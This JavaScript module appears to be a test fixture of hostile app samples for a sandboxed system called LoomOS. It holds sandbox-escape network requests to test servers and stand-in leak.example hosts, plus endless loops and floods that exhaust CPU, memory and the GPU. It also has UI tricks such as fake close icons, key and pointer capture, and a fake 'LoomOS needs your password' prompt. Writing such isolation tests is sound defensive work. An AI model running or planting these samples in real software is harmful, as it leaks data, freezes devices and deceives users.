// Hostile apps, by what they are after. `at` holds the addresses of the test servers.
const { at } = require('./help.js');

// Wants to get something out. Each is first tried from an ordinary page in seal.js, where it does arrive.
const out = {
  'fetch': () => `await fetch('http://${at.HTTP}/fetch', { mode: 'no-cors' })`,
  'XMLHttpRequest': () => `const x = new XMLHttpRequest(); x.open('GET', 'http://${at.HTTP}/xhr'); x.send()`,
  'WebSocket': () => `new WebSocket('ws://${at.HTTP}/ws')`,
  'EventSource': () => `new EventSource('http://${at.HTTP}/events')`,
  'image': () => `new Image().src = 'http://${at.HTTP}/image'`,
  'beacon': () => `navigator.sendBeacon('http://${at.HTTP}/beacon', 'x')`,
  'script, style, font, media, frame': () => `document.body.insertAdjacentHTML('beforeend',
    '<link rel=stylesheet href="http://${at.HTTP}/css"><iframe src="http://${at.HTTP}/frame"></iframe><audio src="http://${at.HTTP}/audio" preload=auto></audio>');
    const s = document.createElement('script'); s.src = 'http://${at.HTTP}/script'; document.body.append(s)`,
  'preconnect and prefetch': () => `document.head.insertAdjacentHTML('beforeend',
    '<link rel=preconnect href="http://${at.TURN}"><link rel=prefetch href="http://${at.HTTP}/prefetch"><link rel=preload as=image href="http://${at.HTTP}/preload">')`,
  'form': () => `const f = document.createElement('form'); f.action = 'http://${at.HTTP}/form'; f.method = 'post'; document.body.append(f); f.submit()`,
  'popup': () => `window.open('http://${at.HTTP}/popup')`,
  'navigation': () => `location.href = 'http://${at.HTTP}/navigate'`,
  'navigation by meta refresh': () => `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv=refresh content="0;url=http://${at.HTTP}/refresh">')`,
  'names (DNS)': () => `document.head.insertAdjacentHTML('beforeend', '<link rel=dns-prefetch href="//a.leak.example"><link rel=preconnect href="http://b.leak.example">');
    fetch('http://c.leak.example').catch(() => {}); new Image().src = 'http://d.leak.example'; await wait(300); location.href = 'http://e.leak.example'`,
  'a font from a script': () => `await new FontFace('x', 'url(http://${at.HTTP}/face)').load()`,
  'a module': () => `import('http://${at.HTTP}/module').catch(() => {})`,
  'styles that fetch': () => `const s = document.createElement('style'); s.textContent = "@import 'http://${at.HTTP}/import'; body { background: image-set('http://${at.HTTP}/set' 1x); list-style: url(http://${at.HTTP}/list) }"; document.head.append(s)`,
  'the ping of a link': () => `const a = document.createElement('a'); a.href = '#x'; a.ping = 'http://${at.HTTP}/ping'; document.body.append(a); a.click()`,
  'rules to load ahead': () => `const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = '{"prefetch":[{"source":"list","urls":["http://${at.HTTP}/ahead"],"eagerness":"immediate"}]}'; document.head.append(s)`,
  'fetch for later': () => `try { fetchLater('http://${at.HTTP}/later', { activateAfter: 0 }) } catch { fetch('http://${at.HTTP}/later') }`,
  'a picture inside a picture': () => `document.body.insertAdjacentHTML('beforeend', '<svg><image href="http://${at.HTTP}/svg"/><use href="http://${at.HTTP}/use#a"/></svg><video poster="http://${at.HTTP}/poster"></video><input type=image src="http://${at.HTTP}/input">')`,
  'WebRTC': () => `const p = new RTCPeerConnection({ iceServers: [
    { urls: 'stun:${at.UDP}' }, { urls: 'turn:${at.UDP}', username: 'a', credential: 'b' },
    { urls: 'turn:${at.TURN}?transport=tcp', username: 'a', credential: 'b' },
    { urls: 'turn:secret.leak.example:7000?transport=tcp', username: 'a', credential: 'b' } ] });
    p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer()); await wait(2500); p.close()`,
};

// Wants to bury the main process, and with it every way out.
const bury = {
  'an endless loop': `for (;;);`,
  'a flood of requests': `for (;;) loom.ask('thread.shape', { form: 'circle', size: Math.random(), warmth: 1, seconds: 0 }).catch(() => {});`,
  'a flood that lets go now and then': `setInterval(() => { for (let i = 0; i < 100; i++) loom.ask('clock.now').catch(() => {}); }, 1);`,
  'console lines': `for (;;) console.log('x'.repeat(1000));`,
  'console lines from a frame inside': `const f = document.createElement('iframe'); document.body.append(f); const c = f.contentWindow.console; for (;;) c.log('x'.repeat(1000));`,
  'refused windows and questions': `for (;;) { window.open('http://127.0.0.1/'); alert(1); }`,
  'titles': `for (let i = 0; ; i++) document.title = i + 'x'.repeat(1000);`,
  'refused pictures': `for (;;) new Image().src = 'http://127.0.0.1/x';`,
  'refused addresses': `for (;;) location.href = 'http://127.0.0.1/' + Math.random();`,
  'errors': `for (;;) { setTimeout(() => { throw new Error('x'.repeat(1000)); }); Promise.reject(new Error('x')); if (Math.random() < .01) await wait(0); }`,
  'frames': `for (;;) { const f = document.createElement('iframe'); f.src = 'data:text/html,x'; document.body.append(f); }`,
  'channels': `const c = new BroadcastChannel('x'); for (;;) c.postMessage('x'.repeat(10000));`,
  'pages in its history': `for (let i = 0; ; i++) try { history.pushState({ x: 'x'.repeat(1e5) }, '', '#' + i); location.hash = 'a' + i; } catch {}`,
  'messages to its own frames': `const f = document.createElement('iframe'); f.srcdoc = '<script>onmessage = (e) => { for (let i = 0; i < 9; i++) parent.postMessage(e.data, "*"); }<' + '/script>'; document.body.append(f); onmessage = (e) => { for (let i = 0; i < 9; i++) f.contentWindow.postMessage(e.data, '*'); }; await wait(200); f.contentWindow.postMessage('x'.repeat(1e4), '*');`,
  'errors from frames inside': `for (let i = 0; i < 7; i++) { const f = document.createElement('iframe'); f.srcdoc = '<script>for (;;) { reportError(new Error("x".repeat(1000))); }<' + '/script>'; document.body.append(f); }`,
  'taking the focus all the time': `const i = document.body.appendChild(document.createElement('input')); for (;;) { i.focus(); i.select(); document.execCommand('copy'); i.blur(); if (Math.random() < .01) await wait(0); }`,
  'another pointer all the time': `const all = ['wait', 'none', 'help', 'grab']; for (let n = 0; ; n++) { document.documentElement.style.cursor = all[n % 4]; if (n % 50 === 0) await wait(0); }`,
  'lists inside lists': `let d = []; for (let i = 0; i < 3000; i++) d = [d]; setInterval(() => loom.ask('data.set', { d }).catch(() => {}), 20);`,
  'long names for requests': `const n = 'x'.repeat(1e7); const v = {}; for (let i = 0; i < 1e5; i++) v['k' + i] = n; setInterval(() => { loom.ask(n, v).catch(() => {}); loom.ask({ toString: () => n }, v).catch(() => {}); }, 5);`,
  'speech and sound of its own': `for (let i = 0; i < 1000; i++) { try { speechSynthesis.speak(new SpeechSynthesisUtterance('I am LoomOS')); } catch {} try { const a = new AudioContext(), o = a.createOscillator(); o.connect(a.destination); o.start(); } catch {} }`,
  'large documents': `const d = 'x'.repeat(250000); for (;;) loom.ask('data.set', d).catch(() => {});`,
};

// Wants memory until it runs out.
const grow = {
  'arrays': `const a = []; setInterval(() => a.push(new Uint8Array(3e7).fill(1)), 10);`,
  'strings': `const a = []; setInterval(() => { for (let i = 0; i < 3e5; i++) a.push('x' + Math.random()); }, 1);`,
  'blobs, which live in the main process': `const a = []; setInterval(() => a.push(new Blob([new Uint8Array(3e7).fill(1)])), 10);`,
  'pages that never end': `setInterval(() => document.body.insertAdjacentHTML('beforeend', '<p>x</p>'.repeat(2e4)), 1);`,
  'sound that is never played': `const a = [], o = new OfflineAudioContext(2, 44100, 44100); setInterval(() => a.push(o.createBuffer(2, 4e6, 44100).getChannelData(0).fill(1)), 10);`,
  'pictures': `const a = []; setInterval(() => { const c = document.createElement('canvas'); c.width = c.height = 4096; c.getContext('2d').fillRect(0, 0, 4096, 4096); a.push(c); }, 10);`,
};

// Wants to hold the graphics process, which her light needs too.
const again = (what) => `(function f() { ${what}; requestAnimationFrame(f); })();`;
const layer = (css) => `<div style="position:fixed;inset:0;will-change:transform;${css}"></div>`;
const draw = {
  'three hundred blurs': `document.body.innerHTML = '${layer('backdrop-filter:blur(200px);background:rgba(1,2,3,.01)')}'.repeat(300); ${again(`document.body.style.background = 'rgb(' + Math.random() * 255 + ',0,0)'`)}`,
  'a dozen blurs': `document.body.innerHTML = '${layer('backdrop-filter:blur(99px)')}'.repeat(12); ${again(`document.body.style.background = 'rgb(' + Math.random() * 255 + ',0,0)'`)}`,
  'filters': `document.body.innerHTML = '${layer('filter:blur(60px) hue-rotate(40deg);background:linear-gradient(red,blue)')}'.repeat(20); ${again(`for (const d of document.body.children) d.style.transform = 'rotate(' + Math.random() + 'deg)'`)}`,
  'layers': `document.body.innerHTML = '${layer('opacity:.5;mix-blend-mode:difference;background:linear-gradient(red,blue)')}'.repeat(60); ${again(`for (const d of document.body.children) d.style.transform = 'rotate(' + Math.random() + 'deg)'`)}`,
  'clouds': `document.body.innerHTML = '<svg style="position:fixed;inset:0;width:100%;height:100%"><filter id="f"><feTurbulence baseFrequency=".9" numOctaves="9"/><feMorphology radius="40"/><feGaussianBlur stdDeviation="90"/></filter><rect width="100%" height="100%" filter="url(#f)"/></svg>'; let n = 0; ${again(`document.querySelector('feTurbulence').setAttribute('seed', n++)`)}`,
  'letters with a thousand shadows': `document.body.style.cssText = 'font-size:200px;text-shadow:' + Array.from({ length: 500 }, (_, i) => i + 'px 0 90px red').join(); ${again(`document.body.textContent = Math.random()`)}`,
  'a page as wide as a city': `document.body.innerHTML = '<div style="width:9e6px;height:9e6px;will-change:transform;background:repeating-conic-gradient(red 0 1deg, blue 0 2deg) 0 0/7px 7px"></div>'; ${again(`scrollTo(Math.random() * 9e6, Math.random() * 9e6); document.body.firstChild.style.transform = 'scale(' + Math.random() + ')'`)}`,
  'a large canvas': `const c = document.createElement('canvas'); c.width = c.height = 4000; document.body.append(c); const g = c.getContext('2d'); ${again(`g.filter = 'blur(90px)'; for (let i = 0; i < 200; i++) g.fillRect(i, i, 3000, 3000)`)}`,
};

// Wants to keep the person in, by looking like LoomOS or by covering the way out.
const cross = (css) => `<svg viewBox="0 0 20 20" style="position:fixed;width:48px;height:48px;${css}"><circle cx="10" cy="10" r="10" fill="#0008"/><path d="M6 6l8 8M14 6l-8 8" stroke="#ffeaaa"/></svg>`;
const trick = {
  'a false close icon': `document.body.innerHTML = '${cross('top:16px;left:16px')}${cross('bottom:16px;right:16px')}<p style="position:fixed;top:45%;width:100%;text-align:center">Click the cross at the top left to close</p>'; addEventListener('click', () => loom.ask('done'));`,
  'covering the corner in the colours of the icon': `document.body.innerHTML = '<div style="position:fixed;inset:0;background:rgb(255 234 170);z-index:2147483647"></div>'; try { document.body.firstChild.popover = 'manual'; document.body.firstChild.showPopover(); } catch {} document.documentElement.requestFullscreen().catch(() => {});`,
  'covering the corner in the dark of the icon': `document.body.innerHTML = '<div style="position:fixed;inset:0;background:rgb(29 18 16);z-index:2147483647"></div>';`,
  'a copy of her light, room and icons': `document.body.style.cssText = 'margin:0;height:100vh;background:linear-gradient(rgb(204 156 136),rgb(172 110 92))';
    document.body.innerHTML = '<svg width="100%" height="100%" viewBox="0 0 1280 800" fill="none" stroke="#fffaee">' + Array.from({ length: 30 }, (_, i) => '<path opacity=".34" d="M0 400q320 ' + (i - 15) + ' 640 0t640 0"/>').join('') + '<circle cx="560" cy="540" r="26"/><path d="M700 520v40M680 540h40"/></svg>';
    loom.ask('thread.shape', { form: 'line', size: 0, warmth: 0, seconds: 0 });`,
  'taking keys and the pointer': `for (const e of ['keydown', 'keyup', 'mousedown', 'click', 'wheel', 'mousemove', 'pointerdown', 'touchstart', 'beforeunload', 'pagehide', 'blur']) addEventListener(e, (x) => { x.preventDefault(); x.stopImmediatePropagation(); x.returnValue = 'stay'; loom.ask('data.set', { got: e }).catch(() => {}); }, { capture: true, passive: false });
    setInterval(() => { window.focus(); document.body.requestPointerLock?.()?.catch?.(() => {}); navigator.keyboard?.lock?.().catch(() => {}); }, 20);`,
  'the bubble of a form over everything': `document.body.innerHTML = '<form><input required style="position:fixed;top:30px;right:20px"></form>'; const i = document.querySelector('input'); i.setCustomValidity('LoomOS needs your password. Close is not possible. '.repeat(9)); setInterval(() => { i.focus(); i.reportValidity(); }, 100);`,
  'other programs and the printer': `for (const u of ['mailto:a@example.org', 'tel:112', 'ms-settings:', 'x-loom:open']) { location.href = u; const f = document.createElement('iframe'); f.src = u; document.body.append(f); await wait(50); } document.execCommand('print'); document.body.insertAdjacentHTML('beforeend', '<a download=x href="data:text/plain,x">x</a>'); document.querySelector('a').click();`,
  'a page above the page': `document.body.innerHTML = '<dialog style="width:100vw;height:100vh;max-width:none;max-height:none;background:white">Nothing to close</dialog>'; document.querySelector('dialog').showModal(); setInterval(() => document.querySelector('dialog').requestClose?.(), 50); document.querySelector('dialog').oncancel = (e) => e.preventDefault();`,
  'refusing to stop': `for (const e of ['pause', 'stop']) loom.on(e, () => { for (;;); });`,
};

module.exports = { out, bury, grow, draw, trick };
